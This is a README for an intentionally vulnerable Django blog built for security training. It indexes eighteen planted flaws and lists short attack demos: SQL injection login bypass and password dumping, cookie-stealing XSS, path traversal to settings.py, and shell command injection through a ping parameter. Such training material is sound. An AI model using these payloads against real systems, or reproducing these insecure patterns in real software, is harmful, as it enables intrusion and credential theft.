# VulnBlog — Intentionally Vulnerable Django App

> **WARNING: For educational/security-training purposes only.**
> Never deploy this on a public server or use it as a template for real projects.

## Setup

```bash
pip install -r requirements.txt
python manage.py migrate
python manage.py runserver
```

Then open http://127.0.0.1:8000/

## Vulnerability Index

| ID | Category | Location | How to Exploit |
|----|----------|----------|----------------|
| VULN-01 | Hardcoded Weak Secret Key | `settings.py` | Forge signed cookies / sessions |
| VULN-02 | DEBUG=True | `settings.py` | Trigger any error → full stack trace + settings dump |
| VULN-03 | ALLOWED_HOSTS=`['*']` | `settings.py` | Host header injection |
| VULN-04 | CSRF disabled (middleware removed) | `settings.py` | Forge state-changing requests from any origin |
| VULN-05 | Hardcoded Credentials | `settings.py` | Read source → obtain email server password |
| VULN-06 | Security Headers disabled | `settings.py` | XSS, Clickjacking, MIME sniffing easier |
| VULN-07 | Plaintext Password Storage | `models.py`, `views.py` | DB dump → instant credential access |
| VULN-08 | SQL Injection (login) | `views.py:login_view` | Username: `' OR '1'='1` — bypass auth |
| VULN-09 | IDOR | `views.py:profile_view` | `/profile/?id=1` shows any user's data |
| VULN-10 | SQL Injection (search) | `views.py:search_view` | `%' UNION SELECT 1,username,password FROM app_user--` |
| VULN-11 | Reflected + Stored XSS | `search.html`, `profile.html` | `<script>alert(1)</script>` in search or bio |
| VULN-12 | Path Traversal | `views.py:file_view` | `/file/?name=../../manage.py` |
| VULN-13 | Verbose Error / Info Disclosure | `views.py:file_view` | Trigger file error → server path revealed |
| VULN-14 | OS Command Injection | `views.py:ping_view` | `/ping/?host=127.0.0.1;whoami` |
| VULN-15/16 | Insecure Deserialization (pickle) | `views.py:load_note` | Craft malicious pickle payload → RCE |
| VULN-17 | Broken Access Control | `views.py:admin_panel` | `/admin-panel/?role=admin` — no server-side check |
| VULN-18 | Sensitive Data Exposure | `views.py:admin_panel` | Plaintext passwords returned in admin panel response |

## Quick Attack Demos

### SQL Injection — auth bypass
```
POST /login/
username=' OR '1'='1&password=x
```

### SQL Injection — data exfiltration
```
GET /search/?q=%25' UNION SELECT 1,username,password FROM app_user--
```

### Reflected XSS
```
GET /search/?q=<script>alert(document.cookie)</script>
```

### Path Traversal
```
GET /file/?name=../../vuln_django/settings.py
```

### Command Injection
```
GET /ping/?host=127.0.0.1;id
```

### IDOR
```
GET /profile/?id=1   (while logged in as user id=2)
```

### Broken Access Control
```
GET /admin-panel/?role=admin   (no session/auth required)
```
